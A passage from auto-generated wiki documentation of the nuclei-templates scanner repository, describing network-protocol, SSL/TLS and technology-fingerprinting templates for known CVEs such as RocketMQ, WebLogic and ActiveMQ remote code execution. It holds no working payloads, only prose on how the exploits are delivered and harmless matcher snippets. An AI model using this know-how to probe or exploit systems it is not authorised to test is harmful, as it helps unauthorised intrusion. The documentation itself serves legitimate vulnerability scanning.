This concludes the documentation for “3.4 CMS-Specific Vulnerabilities”.

Sources:  
- [http/cves/2023/CVE-2023-6063.yaml]()  
- [http/cves/2023/CVE-2023-46347.yaml]()  
- [http/cves/2024/CVE-2024-2879.yaml]()  
- [http/cves/2023/CVE-2023-27034.yaml]()  
- [http/vulnerabilities/wordpress/wordpress-accessible-wpconfig.yaml]()  
- [http/cves/2025/CVE-2025-51586.yaml]()  
- [http/vulnerabilities/prestashop/prestashop-cartabandonmentpro-file-upload.yaml]()  
- [http/cves/2025/CVE-2025-11307.yaml]()  
- [http/cves/2019/CVE-2019-7139.yaml]()  
- [http/cves/2016/CVE-2016-6195.yaml]()  
- [http/cves/2024/CVE-2024-3656.yaml]()  
- [http/cves/2024/CVE-2024-8698.yaml]()

---

# Page: Network Protocol and SSL/TLS Vulnerabilities

# Network Protocol and SSL/TLS Vulnerabilities

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.pre-commit-config.yml](.pre-commit-config.yml)
- [.yamllint](.yamllint)
- [http/cves/2018/CVE-2018-6882.yaml](http/cves/2018/CVE-2018-6882.yaml)
- [http/cves/2020/CVE-2020-25780.yaml](http/cves/2020/CVE-2020-25780.yaml)
- [http/cves/2022/CVE-2022-4059.yaml](http/cves/2022/CVE-2022-4059.yaml)
- [http/cves/2023/CVE-2023-6909.yaml](http/cves/2023/CVE-2023-6909.yaml)
- [http/cves/2024/CVE-2024-20767.yaml](http/cves/2024/CVE-2024-20767.yaml)
- [http/cves/2024/CVE-2024-6205.yaml](http/cves/2024/CVE-2024-6205.yaml)
- [http/cves/2024/CVE-2024-7928.yaml](http/cves/2024/CVE-2024-7928.yaml)
- [http/cves/2025/CVE-2025-40554.yaml](http/cves/2025/CVE-2025-40554.yaml)
- [http/misconfiguration/installer/jackett-installer.yaml](http/misconfiguration/installer/jackett-installer.yaml)
- [http/misconfiguration/openbmcs/openbmcs-ssrf.yaml](http/misconfiguration/openbmcs/openbmcs-ssrf.yaml)
- [http/vulnerabilities/generic/request-based-interaction.yaml](http/vulnerabilities/generic/request-based-interaction.yaml)
- [javascript/cves/2016/CVE-2016-8706.yaml](javascript/cves/2016/CVE-2016-8706.yaml)
- [javascript/cves/2020/CVE-2020-4429.yaml](javascript/cves/2020/CVE-2020-4429.yaml)
- [javascript/cves/2020/CVE-2020-7247.yaml](javascript/cves/2020/CVE-2020-7247.yaml)
- [javascript/cves/2023/CVE-2023-34039.yaml](javascript/cves/2023/CVE-2023-34039.yaml)
- [javascript/cves/2023/CVE-2023-46604.yaml](javascript/cves/2023/CVE-2023-46604.yaml)
- [javascript/cves/2023/CVE-2023-48795.yaml](javascript/cves/2023/CVE-2023-48795.yaml)
- [javascript/cves/2024/CVE-2024-23897.yaml](javascript/cves/2024/CVE-2024-23897.yaml)
- [javascript/cves/2024/CVE-2024-45519.yaml](javascript/cves/2024/CVE-2024-45519.yaml)
- [javascript/default-logins/mssql-default-logins.yaml](javascript/default-logins/mssql-default-logins.yaml)
- [javascript/default-logins/postgres-default-logins.yaml](javascript/default-logins/postgres-default-logins.yaml)
- [javascript/default-logins/redis-default-logins.yaml](javascript/default-logins/redis-default-logins.yaml)
- [javascript/default-logins/ssh-default-logins.yaml](javascript/default-logins/ssh-default-logins.yaml)
- [javascript/detection/mssql-detect.yaml](javascript/detection/mssql-detect.yaml)
- [javascript/detection/ntp-version-detect.yaml](javascript/detection/ntp-version-detect.yaml)
- [network/cves/2011/CVE-2011-2523.yaml](network/cves/2011/CVE-2011-2523.yaml)
- [network/cves/2015/CVE-2015-3306.yaml](network/cves/2015/CVE-2015-3306.yaml)
- [network/cves/2016/CVE-2016-2004.yaml](network/cves/2016/CVE-2016-2004.yaml)
- [network/cves/2016/CVE-2016-3510.yaml](network/cves/2016/CVE-2016-3510.yaml)
- [network/cves/2017/CVE-2017-3881.yaml](network/cves/2017/CVE-2017-3881.yaml)
- [network/cves/2017/CVE-2017-5645.yaml](network/cves/2017/CVE-2017-5645.yaml)
- [network/cves/2018/CVE-2018-2628.yaml](network/cves/2018/CVE-2018-2628.yaml)
- [network/cves/2018/CVE-2018-2893.yaml](network/cves/2018/CVE-2018-2893.yaml)
- [network/cves/2020/CVE-2020-11981.yaml](network/cves/2020/CVE-2020-11981.yaml)
- [network/cves/2020/CVE-2020-1938.yaml](network/cves/2020/CVE-2020-1938.yaml)
- [network/cves/2021/CVE-2021-44521.yaml](network/cves/2021/CVE-2021-44521.yaml)
- [network/cves/2022/CVE-2022-0543.yaml](network/cves/2022/CVE-2022-0543.yaml)
- [network/cves/2022/CVE-2022-24706.yaml](network/cves/2022/CVE-2022-24706.yaml)
- [network/cves/2022/CVE-2022-31793.yaml](network/cves/2022/CVE-2022-31793.yaml)
- [network/cves/2023/CVE-2023-33246.yaml](network/cves/2023/CVE-2023-33246.yaml)
- [network/detection/activemq-openwire-transport-detect.yaml](network/detection/activemq-openwire-transport-detect.yaml)
- [network/detection/apache-activemq-detect.yaml](network/detection/apache-activemq-detect.yaml)
- [network/detection/axigen-mail-server-detect.yaml](network/detection/axigen-mail-server-detect.yaml)
- [network/detection/bluecoat-telnet-proxy-detect.yaml](network/detection/bluecoat-telnet-proxy-detect.yaml)
- [network/detection/cisco-finger-detect.yaml](network/detection/cisco-finger-detect.yaml)
- [network/detection/detect-addpac-voip-gateway.yaml](network/detection/detect-addpac-voip-gateway.yaml)
- [network/detection/expn-mail-detect.yaml](network/detection/expn-mail-detect.yaml)
- [network/detection/iplanet-imap-detect.yaml](network/detection/iplanet-imap-detect.yaml)
- [network/detection/mikrotik-ssh-detect.yaml](network/detection/mikrotik-ssh-detect.yaml)
- [network/detection/riak-detect.yaml](network/detection/riak-detect.yaml)
- [network/detection/sap-router.yaml](network/detection/sap-router.yaml)
- [network/detection/starttls-mail-detect.yaml](network/detection/starttls-mail-detect.yaml)
- [network/enumeration/smtp/smtp-commands-enum.yaml](network/enumeration/smtp/smtp-commands-enum.yaml)
- [network/enumeration/smtp/smtp-user-enum.yaml](network/enumeration/smtp/smtp-user-enum.yaml)
- [network/misconfig/sap-router-info-leak.yaml](network/misconfig/sap-router-info-leak.yaml)

</details>



## Purpose and Scope

This document describes the network protocol and SSL/TLS vulnerability detection system within the nuclei-templates repository. It covers the structure, purpose, and implementation of templates that target vulnerabilities in network services (such as RocketMQ, WebLogic, Tomcat, Redis, FTP, Cassandra, and others) and SSL/TLS configurations (such as self-signed, expired, or mismatched certificates, and deprecated protocol versions).

This page focuses on **network-level and SSL/TLS vulnerabilities**. For web application vulnerabilities, see [HTTP/Web Application Vulnerabilities](#3.2). For CMS-specific issues, see [CMS-Specific Vulnerabilities](#3.4).

---

## System Overview

The nuclei-templates repository includes a dedicated set of templates for detecting vulnerabilities in network protocols and SSL/TLS configurations. These templates are primarily located under the `network/` and `javascript/` directories for network protocols, and `ssl/` for SSL/TLS. They are designed to be executed by the Nuclei engine, which interprets the YAML-based templates and performs protocol-specific interactions (e.g., TCP, SSL handshakes, JavaScript-driven network requests) to identify security issues.

### Key Capabilities

- Detection of remote code execution (RCE), deserialization, file inclusion, and authentication bypasses in network services.
- Identification of SSL/TLS misconfigurations, such as self-signed, expired, or mismatched certificates, and deprecated protocol versions.
- Use of protocol-specific payloads and matchers for accurate detection.
- Support for both authenticated and unauthenticated attack surfaces.

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[ssl/self-signed-ssl.yaml:1-23]()  
[ssl/deprecated-tls.yaml:1-47]()  
[ssl/expired-ssl.yaml:1-27]()  
[ssl/mismatched-ssl-certificate.yaml:1-28]()  
[ssl/tls-version.yaml:1-49]()  
[javascript/cves/2024/CVE-2024-23897.yaml:1-72]()  
[javascript/cves/2023/CVE-2023-46604.yaml:1-73]()  

---

## High-Level Architecture

### Diagram: "Network and SSL/TLS Vulnerability Template Flow"

```mermaid
flowchart TB
    subgraph "NucleiEngine"
        NucleiEngine["Nuclei Engine"]
    end
    subgraph "TemplateSources"
        NetworkCVEs["network/cves/<year>/CVE-*.yaml"]
JSCVEs["javascript/cves/<year>/CVE-*.yaml"]
        SSLTemplates["ssl/*.yaml"]
    end
    NucleiEngine -->|parses| NetworkCVEs
    NucleiEngine -->|parses| JSCVEs
    NucleiEngine -->|parses| SSLTemplates
    NetworkCVEs -->|define| TCPChecks["tcp:"]
    JSCVEs -->|define| JSChecks["javascript:"]
    SSLTemplates -->|define| SSLChecks["ssl:"]
    TCPChecks -->|execute| NetworkServices["Network Services"]
    JSChecks -->|execute| NetworkServices
    SSLChecks -->|execute| SSLServices["SSL/TLS Endpoints"]
    NucleiEngine -->|collects| Results["Scan Results"]
```

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[ssl/self-signed-ssl.yaml:1-23]()  
[ssl/deprecated-tls.yaml:1-47]()  
[ssl/expired-ssl.yaml:1-27]()  
[ssl/mismatched-ssl-certificate.yaml:1-28]()  
[ssl/tls-version.yaml:1-49]()  
[javascript/cves/2024/CVE-2024-23897.yaml:1-72]()  
[javascript/cves/2023/CVE-2023-46604.yaml:1-73]()  

---

## Template Structure and Protocol Coverage

### Network Protocol Vulnerability Templates

Network protocol templates are YAML files under `network/cves/` and `javascript/cves/` and related directories. They use the `tcp:` or `javascript:` blocks to define protocol interactions, payloads, and matchers.

#### Example Protocols and Vulnerabilities

| Protocol/Service | Example CVEs / Templates | Description |
|------------------|-------------------------|-------------|
| RocketMQ         | CVE-2023-33246          | RCE via update configuration ([network/cves/2023/CVE-2023-33246.yaml]()) |
| WebLogic         | CVE-2016-3510, CVE-2018-2628, CVE-2018-2893 | Java deserialization RCE ([network/cves/2016/CVE-2016-3510.yaml](), [network/cves/2018/CVE-2018-2628.yaml](), [network/cves/2018/CVE-2018-2893.yaml]()) |
| Tomcat (AJP)     | CVE-2020-1938           | Ghostcat file read/inclusion ([network/cves/2020/CVE-2020-1938.yaml]()) |
| Redis            | CVE-2022-0543, CVE-2020-11981 | Lua sandbox escape RCE, Command Injection ([network/cves/2022/CVE-2022-0543.yaml](), [network/cves/2020/CVE-2020-11981.yaml]()) |
| FTP (VSFTPD, ProFTPd) | CVE-2011-2523, CVE-2015-3306 | Backdoor and mod_copy RCE ([network/cves/2011/CVE-2011-2523.yaml](), [network/cves/2015/CVE-2015-3306.yaml]()) |
| Cassandra        | CVE-2021-44521          | Unsafe UDF RCE ([network/cves/2021/CVE-2021-44521.yaml]()) |
| CouchDB          | CVE-2022-24706          | Erlang distribution RCE ([network/cves/2022/CVE-2022-24706.yaml]()) |
| Cisco IOS        | CVE-2017-3881           | Telnet CMP RCE ([network/cves/2017/CVE-2017-3881.yaml]()) |
| Jenkins          | CVE-2024-23897          | Arbitrary File Read ([javascript/cves/2024/CVE-2024-23897.yaml]()) |
| Apache ActiveMQ  | CVE-2023-46604          | Remote Code Execution (Deserialization) ([javascript/cves/2023/CVE-2023-46604.yaml]()) |

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[network/cves/2016/CVE-2016-3510.yaml:1-58]()  
[network/cves/2020/CVE-2020-1938.yaml:1-48]()  
[network/cves/2022/CVE-2022-0543.yaml:1-50]()  
[network/cves/2020/CVE-2020-11981.yaml:1-84]()  
[network/cves/2011/CVE-2011-2523.yaml:1-58]()  
[network/cves/2015/CVE-2015-3306.yaml:1-52]()  
[network/cves/2021/CVE-2021-44521.yaml:1-79]()  
[network/cves/2022/CVE-2022-24706.yaml:1-71]()  
[network/cves/2017/CVE-2017-3881.yaml:1-51]()  
[network/cves/2018/CVE-2018-2628.yaml:1-53]()  
[network/cves/2018/CVE-2018-2893.yaml:1-72]()  
[javascript/cves/2024/CVE-2024-23897.yaml:1-72]()  
[javascript/cves/2023/CVE-2023-46604.yaml:1-73]()  

---

### SSL/TLS Vulnerability Templates

SSL/TLS templates are YAML files under the `ssl/` directory. They use the `ssl:` block to define certificate and protocol checks.

#### Example SSL/TLS Issues Detected

| Template File | Issue Detected | Description |
|---------------|----------------|-------------|
| self-signed-ssl.yaml | Self-signed certificate | Detects if the certificate is not issued by a trusted CA ([ssl/self-signed-ssl.yaml]()) |
| expired-ssl.yaml | Expired certificate | Detects if the certificate is past its validity period ([ssl/expired-ssl.yaml]()) |
| mismatched-ssl-certificate.yaml | Hostname mismatch | Detects if the certificate CN/SAN does not match the host ([ssl/mismatched-ssl-certificate.yaml]()) |
| deprecated-tls.yaml | Deprecated protocol | Detects use of SSLv3, TLS 1.0, or TLS 1.1 ([ssl/deprecated-tls.yaml]()) |
| tls-version.yaml | TLS version enumeration | Extracts supported TLS protocol versions ([ssl/tls-version.yaml]()) |
| ssl-issuer.yaml | Certificate issuer extraction | Extracts issuer organization ([ssl/detect-ssl-issuer.yaml]()) |
| ssl-dns-names.yaml | SAN extraction | Extracts Subject Alternative Names ([ssl/ssl-dns-names.yaml]()) |

**Sources:**  
[ssl/self-signed-ssl.yaml:1-23]()  
[ssl/expired-ssl.yaml:1-27]()  
[ssl/mismatched-ssl-certificate.yaml:1-28]()  
[ssl/deprecated-tls.yaml:1-47]()  
[ssl/tls-version.yaml:1-49]()  
[ssl/detect-ssl-issuer.yaml:1-19]()  
[ssl/ssl-dns-names.yaml:1-19]()  

---

## Template Anatomy: Code-to-Concept Mapping

### Diagram: "Template File Structure and Protocol Mapping"

```mermaid
graph TD
    subgraph "network/cves/2023/CVE-2023-33246.yaml"
        id1["id: CVE-2023-33246"]
        info1["info:"]
        tcp1["tcp:"]
        matchers1["matchers:"]
    end
    subgraph "javascript/cves/2024/CVE-2024-23897.yaml"
        id3["id: CVE-2024-23897"]
        info3["info:"]
        js1["javascript:"]
        matchers3["matchers:"]
    end
    subgraph "ssl/self-signed-ssl.yaml"
        id2["id: self-signed-ssl"]
        info2["info:"]
        ssl1["ssl:"]
        matchers2["matchers:"]
    end
    id1 --> info1
    id1 --> tcp1
    tcp1 --> matchers1
    id3 --> info3
    id3 --> js1
    js1 --> matchers3
    id2 --> info2
    id2 --> ssl1
    ssl1 --> matchers2
```

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[ssl/self-signed-ssl.yaml:1-23]()  
[javascript/cves/2024/CVE-2024-23897.yaml:1-72]()  

---

## Protocol-Specific Detection Logic

### TCP-Based Vulnerability Detection

Network protocol templates using the `tcp:` block define:

- **Host/Port**: Target service endpoint.
- **Inputs**: Raw or encoded payloads sent to the service.
- **Matchers**: Conditions to identify successful exploitation (e.g., specific response patterns, OAST/Interactsh callbacks).

**Example:**  
- RocketMQ RCE ([network/cves/2023/CVE-2023-33246.yaml]()) sends a crafted payload to port 10911 and checks for a response containing `serializeTypeCurrentRPC` and a DNS interaction.
- WebLogic deserialization ([network/cves/2016/CVE-2016-3510.yaml]()) sends serialized Java objects to the T3 protocol port (7001) and checks for OAST interaction.

### JavaScript-Based Network Interaction

Some network templates leverage the `javascript:` block for more complex interactions or when a full TCP state machine is required. This allows for dynamic payload generation, multi-step interactions, and conditional logic.

**Example:**
- Jenkins Arbitrary File Read ([javascript/cves/2024/CVE-2024-23897.yaml]()) uses JavaScript to establish two TCP connections, one for "download" and one for "upload", to exploit the CLI command parser vulnerability. It uses `m.OpenTLS` and `m.Open` for connection handling and `conn.Send` and `conn.RecvString` for data exchange.
- Apache ActiveMQ RCE ([javascript/cves/2023/CVE-2023-46604.yaml]()) uses JavaScript to construct and send a malicious OpenWire packet to trigger deserialization, leveraging `nuclei/net` for TCP connection and `nuclei/bytes` for buffer manipulation.

### SSL/TLS Certificate and Protocol Checks

SSL/TLS templates use the `ssl:` block to:

- Connect to the target endpoint.
- Extract certificate fields (issuer, subject, SAN, validity).
- Evaluate protocol versions supported.
- Use matchers to flag misconfigurations (e.g., `self_signed == true`, `expired == true`, `mismatched == true`).

**Example:**  
- Self-signed certificate detection ([ssl/self-signed-ssl.yaml]()) uses a matcher on the `self_signed` field.
- Deprecated TLS detection ([ssl/deprecated-tls.yaml]()) enumerates supported protocol versions and extracts them for reporting.

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[network/cves/2016/CVE-2016-3510.yaml:1-58]()  
[javascript/cves/2024/CVE-2024-23897.yaml:41-56]()  
[javascript/cves/2023/CVE-2023-46604.yaml:47-58]()  
[ssl/self-signed-ssl.yaml:1-23]()  
[ssl/deprecated-tls.yaml:1-47]()  

---

## Example: Template Metadata and Tagging

Templates are annotated with metadata fields to support filtering, reporting, and integration with external tools.

| Field         | Example Value | Description |
|---------------|--------------|-------------|
| `id`          | CVE-2023-33246 | Unique template identifier |
| `severity`    | critical      | Severity of the vulnerability |
| `tags`        | network,cve2023,rocketmq,rce,tcp | Used for filtering and categorization |
| `shodan-query`| product:"oracle weblogic" | Search query for external asset discovery |
| `cve-id`      | CVE-2023-33246 | CVE reference |
| `cwe-id`      | CWE-94        | CWE reference |
| `epss-score`  | 0.94388       | Exploit Prediction Scoring System value |

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[network/cves/2016/CVE-2016-3510.yaml:1-58]()  
[ssl/self-signed-ssl.yaml:1-23]()  

---

## Integration with the Nuclei Engine

The Nuclei engine parses and executes these templates as part of its scanning workflow. The engine interprets the `tcp:`, `javascript:`, and `ssl:` blocks, manages payload delivery, and evaluates matchers to produce scan results.

### Diagram: "Nuclei Engine and Template Execution Flow"

```mermaid
sequenceDiagram
    participant User as "User"
    participant NucleiEngine as "Nuclei Engine"
    participant Template as "network/cves/*.yaml, javascript/cves/*.yaml or ssl/*.yaml"
    participant Target as "Network/SSL Service"
    User->>NucleiEngine: Start scan with template
    NucleiEngine->>Template: Parse YAML (tcp:/javascript:/ssl:)
    NucleiEngine->>Target: Send protocol payload(s)
    Target-->>NucleiEngine: Responds (raw/tls data)
    NucleiEngine->>Template: Evaluate matchers
    NucleiEngine-->>User: Report findings
```

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[ssl/self-signed-ssl.yaml:1-23]()  
[ssl/deprecated-tls.yaml:1-47]()  
[javascript/cves/2024/CVE-2024-23897.yaml:1-72]()  

---

## Summary Table: Notable Network and SSL/TLS Vulnerability Templates

| Template File | Protocol/Service | Vulnerability Type | CVE | Severity |
|---------------|------------------|--------------------|-----|----------|
| network/cves/2023/CVE-2023-33246.yaml | RocketMQ | RCE | CVE-2023-33246 | Critical |
| network/cves/2016/CVE-2016-3510.yaml | WebLogic | Deserialization RCE | CVE-2016-3510 | Critical |
| network/cves/2020/CVE-2020-1938.yaml | Tomcat (AJP) | File Read/Inclusion | CVE-2020-1938 | Critical |
| network/cves/2022/CVE-2022-0543.yaml | Redis | Lua Sandbox Escape RCE | CVE-2022-0543 | Critical |
| network/cves/2011/CVE-2011-2523.yaml | VSFTPD | Backdoor RCE | CVE-2011-2523 | Critical |
| javascript/cves/2024/CVE-2024-23897.yaml | Jenkins | Arbitrary File Read | CVE-2024-23897 | High |
| javascript/cves/2023/CVE-2023-46604.yaml | Apache ActiveMQ | Deserialization RCE | CVE-2023-46604 | Critical |
| ssl/self-signed-ssl.yaml | SSL/TLS | Self-signed Certificate | N/A | Low |
| ssl/expired-ssl.yaml | SSL/TLS | Expired Certificate | N/A | Low |
| ssl/mismatched-ssl-certificate.yaml | SSL/TLS | Hostname Mismatch | N/A | Info |
| ssl/deprecated-tls.yaml | SSL/TLS | Deprecated Protocol | N/A | Info |

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[network/cves/2016/CVE-2016-3510.yaml:1-58]()  
[network/cves/2020/CVE-2020-1938.yaml:1-48]()  
[network/cves/2022/CVE-2022-0543.yaml:1-50]()  
[network/cves/2011/CVE-2011-2523.yaml:1-58]()  
[javascript/cves/2024/CVE-2024-23897.yaml:1-72]()  
[javascript/cves/2023/CVE-2023-46604.yaml:1-73]()  
[ssl/self-signed-ssl.yaml:1-23]()  
[ssl/expired-ssl.yaml:1-27]()  
[ssl/mismatched-ssl-certificate.yaml:1-28]()  
[ssl/deprecated-tls.yaml:1-47]()  

---

## Maintenance and Extensibility

- Templates are updated as new CVEs and SSL/TLS issues are discovered.
- Metadata fields (e.g., `max-request`, `vendor`, `product`, `tags`) support automation and reporting.
- The modular YAML structure allows for easy addition of new network protocol or SSL/TLS checks.

**Sources:**  
[network/cves/2023/CVE-2023-33246.yaml:1-61]()  
[ssl/self-signed-ssl.yaml:1-23]()  
[ssl/deprecated-tls.yaml:1-47]()  

---

## See Also

- [CVE Database Structure](#3.1)
- [HTTP/Web Application Vulnerabilities](#3.2)
- [CMS-Specific Vulnerabilities](#3.4)
- [Technology Detection System](#4)

---

---

# Page: Technology Detection System

# Technology Detection System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [http/cves/2022/CVE-2022-28033.yaml](http/cves/2022/CVE-2022-28033.yaml)
- [http/cves/2022/CVE-2022-31260.yaml](http/cves/2022/CVE-2022-31260.yaml)
- [http/cves/2023/CVE-2023-49494.yaml](http/cves/2023/CVE-2023-49494.yaml)
- [http/cves/2024/CVE-2024-1380.yaml](http/cves/2024/CVE-2024-1380.yaml)
- [http/cves/2024/CVE-2024-6420.yaml](http/cves/2024/CVE-2024-6420.yaml)
- [http/cves/2024/CVE-2024-8963.yaml](http/cves/2024/CVE-2024-8963.yaml)
- [http/exposed-panels/actifio-panel.yaml](http/exposed-panels/actifio-panel.yaml)
- [http/exposed-panels/adapt-panel.yaml](http/exposed-panels/adapt-panel.yaml)
- [http/exposed-panels/aethra-panel.yaml](http/exposed-panels/aethra-panel.yaml)
- [http/exposed-panels/cyberpanel-panel.yaml](http/exposed-panels/cyberpanel-panel.yaml)
- [http/exposed-panels/deepmail-panel.yaml](http/exposed-panels/deepmail-panel.yaml)
- [http/exposed-panels/gitea-login.yaml](http/exposed-panels/gitea-login.yaml)
- [http/exposed-panels/hyperplanning-panel.yaml](http/exposed-panels/hyperplanning-panel.yaml)
- [http/exposed-panels/pronote-panel.yaml](http/exposed-panels/pronote-panel.yaml)
- [http/exposed-panels/quest-panel.yaml](http/exposed-panels/quest-panel.yaml)
- [http/exposed-panels/skeepers-panel.yaml](http/exposed-panels/skeepers-panel.yaml)
- [http/iot/ip-webcam.yaml](http/iot/ip-webcam.yaml)
- [http/miscellaneous/azure-blob-core-detect.yaml](http/miscellaneous/azure-blob-core-detect.yaml)
- [http/misconfiguration/atlantis-dashboard.yaml](http/misconfiguration/atlantis-dashboard.yaml)
- [http/misconfiguration/gitea-public-signup.yaml](http/misconfiguration/gitea-public-signup.yaml)
- [http/misconfiguration/https-to-http-redirect.yaml](http/misconfiguration/https-to-http-redirect.yaml)
- [http/technologies/appdynamics-rum-detect.yaml](http/technologies/appdynamics-rum-detect.yaml)
- [http/technologies/bigip-config-utility-detect.yaml](http/technologies/bigip-config-utility-detect.yaml)
- [http/technologies/favicon-detect.yaml](http/technologies/favicon-detect.yaml)
- [http/technologies/fingerprinthub-web-fingerprints.yaml](http/technologies/fingerprinthub-web-fingerprints.yaml)
- [http/technologies/gitea-detect.yaml](http/technologies/gitea-detect.yaml)
- [http/technologies/hubble-detect.yaml](http/technologies/hubble-detect.yaml)
- [http/technologies/tech-detect.yaml](http/technologies/tech-detect.yaml)

</details>



## Purpose and Scope

The Technology Detection System is a multi-method fingerprinting framework designed to identify web technologies, frameworks, and services running on target systems **before** vulnerability testing. This detection phase enables the security scanner to tailor assessments by selecting the most relevant vulnerability templates based on the discovered technology stack.

The system uses three primary detection approaches:
1. **Favicon hash matching**, leveraging the MurmurHash3 (mmh3) algorithm and base64 encoding, covering over 1,000 technology signatures.
2. **Body content and header pattern matching**, using regex and word matching techniques, integrating Wappalyzer and FingerprintHub databases with 3,000+ technology signatures.
3. **WordPress plugin version detection**, which enumerates installed plugins and parses their readme files to monitor over 84 plugins with automated daily updates.

Detection outputs are normalized as technology tags (e.g., `tech:spring-boot`, `tech:wordpress`) that orchestrate downstream workflows and vulnerability template executions. For deeper insight into vulnerability integration, see [Vulnerability Database System](#3). Workflow stitching of detection and exploitation is elaborated in [Security Workflows](#5).

---

## System Architecture

### Detection Pipeline Overview

The system operates a parallel detection phase prior to scanning, independently running multiple detection templates that identify technologies and assign tags consumed by subsequent vulnerability tests and workflows.

```mermaid
graph TB
    Target["Target URL<br/>{{BaseURL}}"]
    
    subgraph Detection["Technology Detection Phase"]
        FavIcon["Favicon Detection<br/>favicon-detect.yaml<br/>1000+ hash signatures"]
        TechDetect["Pattern Matching<br/>tech-detect.yaml<br/>Wappalyzer-based"]
        FingerHub["FingerprintHub<br/>fingerprinthub-web-fingerprints.yaml<br/>3000+ signatures"]
        WPDetect["WordPress Plugin Detection<br/>wordpress-detect.yaml<br/>Automated updates"]
    end
    
    subgraph Results["Detection Results"]
        Tags["Technology Tags<br/>tech:jira<br/>tech:spring-boot<br/>tech:wordpress"]
    end
    
    subgraph Workflows["Workflow Execution"]
        WF["Security Workflows<br/>jira-workflow.yaml<br/>spring-boot-workflow.yaml"]
        VulnTemplates["Vulnerability Templates<br/>CVE, misconfig, plugin exploits"]
    end
    
    Target --> FavIcon
    Target --> TechDetect
    Target --> FingerHub
    Target --> WPDetect
    
    FavIcon --> Tags
    TechDetect --> Tags
    FingerHub --> Tags
    WPDetect --> Tags
    
    Tags --> WF
    Tags --> VulnTemplates
    
    WF --> VulnTemplates
```

**Characteristics:**
- Each detection template runs independently and concurrently.
- Results aggregate into a unified tag set used for filtering vulnerability templates.
- Workflows leverage tags to orchestrate sequential scans and exploits.

**Sources:** [http/technologies/favicon-detect.yaml:1-1500](), [http/technologies/tech-detect.yaml:1-1000](), [http/technologies/fingerprinthub-web-fingerprints.yaml:1-700](), [workflows/weblogic-workflow.yaml:1-11]()

---

## Detection Method 1: Favicon Hash Matching

### MurmurHash3 (mmh3) Algorithm & base64_py Encoding

This method identifies technologies by hashing favicon files, exploiting the uniqueness of favicon images for fingerprinting. The process:

1. Request `/favicon.ico` (also `/images/favicon.ico` as fallback).
2. Base64 encode the response body using Python base64 encoding (`base64_py`).
3. Compute a MurmurHash3 (mmh3) 32-bit hash on the base64 string.
4. Match the hash against a precompiled hash-to-technology signature database.

**Example Matcher Extract:**

```yaml
matchers:
  - type: dsl
    name: "spring-boot"
    dsl:
      - "status_code==200 && (\"116323821\" == mmh3(base64_py(body)))"
```

### Detection Sample Patterns by Category

| Category              | Example Technologies               | Sample Hashes           | Location in Code                    |
|-----------------------|----------------------------------|------------------------|-----------------------------------|
| Application Servers   | Spring Boot, Apache Tomcat, WebLogic  | 116323821, -297069493, -266008933 | [favicon-detect.yaml:68-70]()       |
| Collaboration Tools    | Atlassian Jira, Slack, Confluence  | 855273746, 99395752, -305179312 | [favicon-detect.yaml:104-116]()     |
| Cloud Platforms        | OpenStack, Proxmox               | 786533217, 213144638    | [favicon-detect.yaml:33-35]()       |
| Network Devices        | Ubiquiti AirOS, Cisco Meraki    | -697231354, 163842882   | [favicon-detect.yaml:289-291]()     |
| Control Panels         | Plesk, cPanel, Webmin           | -134375033, 1993518473, 1453890729| [favicon-detect.yaml:324-326]()    |

### Request Behavior

- Two paths attempted: `/favicon.ico` and `/images/favicon.ico`.
- Host redirects are followed up to 2 times (`host-redirects: true`, `max-redirects: 2`).
- The first hash match stops further probing (`stop-at-first-match: true`).

```yaml
http:
  - method: GET
    path:
      - "{{BaseURL}}/favicon.ico"
      - "{{BaseURL}}/images/favicon.ico"
    stop-at-first-match: true
    host-redirects: true
    max-redirects: 2
```

```mermaid
graph LR
    Request["HTTP GET /favicon.ico"]
    Response["Favicon binary (PNG/ICO)"]
    Encode["base64_py encode (Python base64)"]
    Hash["MurmurHash3 (mmh3) hash"]
    Match["Match known hash => Technology"]
    
    Request --> Response
    Response --> Encode
    Encode --> Hash
    Hash --> Match
```

**Sources:** [http/technologies/favicon-detect.yaml:1-1500]()

---

## Detection Method 2: Pattern Matching and Fingerprinting

### Wappalyzer-Based Detection (`tech-detect.yaml`)

Implements regex and word matchers based on Wappalyzer's technology signatures. It analyzes HTML body content and HTTP headers for unique markers like script tags, meta attributes, footer notes, and JavaScript variables.

**Detection Categories:**
- CMS: WordPress, Jira, XenForo, Vanilla Forums
- JavaScript Frameworks: Angular, React, Vue.js, Next.js
- Servers: Apache, Nginx, IIS
- Libraries: jQuery, Bootstrap, Highcharts

```mermaid
graph TB
    Request_["HTTP GET {{BaseURL}}"]
    Regex["Regex Matchers<br/>Meta tags, script, HTML comments"]
    Word["Word Matchers<br/>Powered by strings, copyrights"]
    Technologies["Detected Technologies"]
    
    Request_ --> Regex
    Request_ --> Word
    Regex --> Technologies
    Word --> Technologies
```

**Example Regex Pattern (Angular detection):**
```yaml
- type: regex
  name: angular
  regex:
    - <[^>]+ ng-version="([\d.]+)"
  condition: or
  part: body
```

**Example Word Matcher (Jira detection):**
```yaml
- type: word
  name: atlassian-jira
  words:
    - "Project Management Software"
    - "atlassian.com/software/jira"
  condition: and
  part: body
```

### FingerprintHub Extended Detection (`fingerprinthub-web-fingerprints.yaml`)

Augments technology coverage with over 3000 signatures, focusing on Asian and Chinese enterprise technologies by matching specific text strings and conditions in response bodies and headers.

**Example AND condition matcher for 360 Enterprise Security:**
```yaml
- type: word
  condition: and
  name: 360-enterprise-security
  words:
    - 360entinst
    - 关于全网部署360私有云的通知
```

This reduces false positives by requiring multiple independent indicators.

```mermaid
graph TB
    ResponseBody["HTTP Response Body"]
    Header["HTTP Response Headers"]
    WappalyzerMatchers["Wappalyzer regex/word matchers"]
    FingerprintHubMatchers["FingerprintHub word matchers"]
    TechTags["Aggregated Technology Tags"]
    
    ResponseBody --> WappalyzerMatchers
    Header --> WappalyzerMatchers
    ResponseBody --> FingerprintHubMatchers
    Header --> FingerprintHubMatchers
    
    WappalyzerMatchers --> TechTags
